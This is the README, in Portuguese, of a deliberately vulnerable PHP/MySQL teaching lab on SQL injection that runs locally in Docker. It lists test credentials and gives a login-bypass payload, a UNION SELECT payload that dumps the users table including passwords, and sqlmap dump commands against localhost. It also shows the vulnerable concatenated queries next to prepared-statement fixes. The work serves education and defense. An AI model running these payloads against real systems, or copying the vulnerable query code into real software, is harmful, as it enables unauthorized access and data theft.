# 🔐 POC — SQL Injection (OWASP A05:2025)

> Aplicação web intencionalmente vulnerável para fins educacionais.

---

## ▶️ Como subir o sistema

### 1. Pré-requisito
- Docker Desktop instalado e rodando

### 2. Subir os containers
```bash
docker-compose up -d --build
```

### 3. Aguardar ~30 segundos e acessar
```
http://localhost:8080
```

### 4. Parar o sistema
```bash
docker-compose down
```

---

## 👤 Credenciais de teste

| E-mail               | Senha     | Perfil  |
|----------------------|-----------|---------|
| admin@empresa.com    | admin123  | Admin   |
| joao@empresa.com     | joao456   | Usuário |

---

## 💉 Ataques de SQL Injection

### Ataque 1 — Bypass de Login (sem saber a senha)
No campo **e-mail**, digite:
```
' OR '1'='1' --
```
No campo **senha**, qualquer coisa.

**SQL gerado:**
```sql
SELECT * FROM usuarios WHERE email = '' OR '1'='1' -- ' AND senha = 'x'
```

### Ataque 2 — Extração de dados via busca
Na página **Buscar**, use:
```
%' UNION SELECT id,nome,email,senha,perfil,criado_em FROM usuarios -- 
```

### Ataque 3 — sqlmap (automatizado)
```bash
# Instalar sqlmap
pip install sqlmap

# Atacar o formulário de login
sqlmap -u "http://localhost:8080" \
  --data="email=test&senha=test" \
  --dbms=mysql \
  --dump \
  --batch

# Atacar a busca
sqlmap -u "http://localhost:8080/pages/buscar.php?q=notebook" \
  --dbms=mysql \
  --dump \
  --batch
```

---

## 🛡️ Defesa — Versão corrigida

### index.php (login) — ANTES (vulnerável)
```php
$sql = "SELECT * FROM usuarios WHERE email = '$email' AND senha = '$senha'";
$result = $conn->query($sql);
```

### index.php (login) — DEPOIS (seguro)
```php
$stmt = $conn->prepare("SELECT * FROM usuarios WHERE email = ? AND senha = ?");
$stmt->bind_param("ss", $email, $senha);
$stmt->execute();
$result = $stmt->get_result();
```

### buscar.php — ANTES (vulnerável)
```php
$sql = "SELECT * FROM produtos WHERE nome LIKE '%$busca%'";
$result = $conn->query($sql);
```

### buscar.php — DEPOIS (seguro)
```php
$termo = "%$busca%";
$stmt = $conn->prepare("SELECT * FROM produtos WHERE nome LIKE ?");
$stmt->bind_param("s", $termo);
$stmt->execute();
$result = $stmt->get_result();
```

---

## 📁 Estrutura do projeto

```
sql-injection-poc/
├── docker-compose.yml
├── mysql/
│   └── init.sql          ← banco de dados inicial
└── app/
    ├── index.php          ← login (VULNERÁVEL)
    ├── assets/css/
    │   └── style.css
    ├── includes/
    │   └── conexao.php
    └── pages/
        ├── dashboard.php
        ├── usuarios.php   ← CRUD de usuários
        ├── produtos.php   ← CRUD de produtos
        ├── buscar.php     ← busca (VULNERÁVEL)
        └── logout.php
```
